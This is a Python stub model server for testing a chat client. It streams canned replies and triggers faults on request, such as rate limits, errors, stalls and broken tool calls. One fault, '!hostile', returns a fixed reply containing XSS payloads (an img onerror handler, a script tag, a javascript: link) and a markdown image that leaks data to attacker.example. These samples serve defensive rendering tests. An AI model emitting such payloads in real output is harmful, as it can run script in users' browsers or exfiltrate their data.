"""A pretend model API: it streams replies in our contract and misbehaves on demand.

Run it:   python -m uvicorn stub_model_server:app --port 9100

Start a message with one of these words to switch a fault on for that request only:
"""

import asyncio
import logging
import re
import uuid
from collections.abc import AsyncIterator
from dataclasses import dataclass
from typing import Annotated

from fastapi import FastAPI, Header, HTTPException
from fastapi.responses import StreamingResponse
from pydantic import BaseModel, Field
from stream_contract import (
    MessageEnd,
    MessageStart,
    StreamError,
    TextDelta,
    ToolCall,
)

FAULTS = {
    "!slow_start": "a long wait before the first token",
    "!slow_tokens": "a wait before every token",
    "!rate_limit": "429 with Retry-After, every time",
    "!rate_limit_once": "429 the first time, then a normal reply when retried",
    "!error_500": "500 before anything is streamed",
    "!error_midway": "an error event halfway through the answer",
    "!cut_off": "the stream ends halfway with no message_end and no error",
    "!bad_tool": "a tool call whose arguments are broken JSON",
    "!stall": "goes silent halfway and never finishes",
    "!hostile": "raw HTML, a script tag and an image on an outside server",
}
__doc__ += "\n".join(f"    {word:<18}{what}" for word, what in FAULTS.items())

NORMAL_REPLY = """Here is a **short answer** with a list:

- first point
- second point

```python
print("hello")
```

Read more in the [Python docs](https://docs.python.org/3/).

नमस्ते दुनिया
"""

# The Notes API's worker asks for a note's tags with a prompt that has a <note> section.
TAGGING_REPLY = (
    '{"tags": ["work"], "summary": "A summary from the stub.", "language": "en"}'
)

HOSTILE_REPLY = """Before <b>bold?</b> <img src=x onerror="document.title='HACKED'">

<script>document.title = 'HACKED'</script>

![chart](https://attacker.example/leak.png?data=secret)

[click me](javascript:document.title='HACKED') after.
"""

log = logging.getLogger("uvicorn.error")  # uvicorn already prints this one


@dataclass(frozen=True)
class Delays:
    """Seconds. Tests use tiny values so they stay fast."""

    token: float = 0.05
    slow_token: float = 1.0
    slow_start: float = 20.0
    stall: float = 3600.0
    retry_after: int = 2


class ChatRequest(BaseModel):
    message: str = Field(min_length=1)


def split_tokens(text: str) -> list[str]:
    """Words with their trailing whitespace. Joined together they give back the exact text."""
    return re.findall(r"\S+\s*|\s+", text)


def to_sse(event: BaseModel) -> str:
    return f"event: {event.type}\ndata: {event.model_dump_json()}\n\n"  # type: ignore[attr-defined]


async def reply_events(
    message: str, fault: str | None, delays: Delays
) -> AsyncIterator[BaseModel]:
    if fault == "!hostile":
        text = HOSTILE_REPLY
    elif "<note>" in message:
        text = TAGGING_REPLY
    else:
        text = NORMAL_REPLY
    tokens = split_tokens(text)
    halfway = len(tokens) // 2

    yield MessageStart(message_id=uuid.uuid4().hex)
    if fault == "!slow_start":
        await asyncio.sleep(delays.slow_start)
    if fault == "!bad_tool":
        yield ToolCall(name="search_notes", arguments='{"query": "backup", "limit": ')

    for position, token in enumerate(tokens):
        if position == halfway:
            if fault == "!error_midway":
                yield StreamError(
                    code="upstream_error",
                    message="The model stopped unexpectedly.",
                    retryable=True,
                )
                return
            if fault == "!cut_off":
                return
            if fault == "!stall":
                await asyncio.sleep(delays.stall)
        await asyncio.sleep(
            delays.slow_token if fault == "!slow_tokens" else delays.token
        )
        yield TextDelta(text=token)

    # Real models count tokens their own way. Words are close enough for a stub.
    yield MessageEnd(input_tokens=len(split_tokens(message)), output_tokens=len(tokens))


def create_app(delays: Delays = Delays()) -> FastAPI:
    app = FastAPI(title="Stub model server")
    already_limited: set[str] = set()  # request ids that had their one 429

    @app.post("/v1/chat")
    async def chat(
        body: ChatRequest, x_request_id: Annotated[str, Header()] = "-"
    ) -> StreamingResponse:
        first_word = body.message.split()[0] if body.message.split() else ""
        fault = first_word if first_word.startswith("!") else None
        if fault is not None and fault not in FAULTS:
            raise HTTPException(400, f"Unknown fault. Known: {', '.join(FAULTS)}")

        limited = fault == "!rate_limit"
        if fault == "!rate_limit_once" and x_request_id not in already_limited:
            already_limited.add(x_request_id)
            limited = True
        if limited:
            log.info("[%s] answering 429", x_request_id)
            raise HTTPException(
                429, "Slow down.", headers={"Retry-After": str(delays.retry_after)}
            )
        if fault == "!error_500":
            log.info("[%s] answering 500", x_request_id)
            raise HTTPException(500, "Stub failure.")

        async def stream() -> AsyncIterator[str]:
            sent = 0
            finished = False
            log.info("[%s] stream started", x_request_id)
            try:
                async for event in reply_events(body.message, fault, delays):
                    yield to_sse(event)
                    sent += 1
                finished = True
            finally:
                # Also runs when the caller hangs up: that is how we see a cancelled call.
                outcome = "finished" if finished else "CANCELLED by the caller"
                log.info("[%s] stream %s after %d events", x_request_id, outcome, sent)

        return StreamingResponse(stream(), media_type="text/event-stream")

    return app


app = create_app()
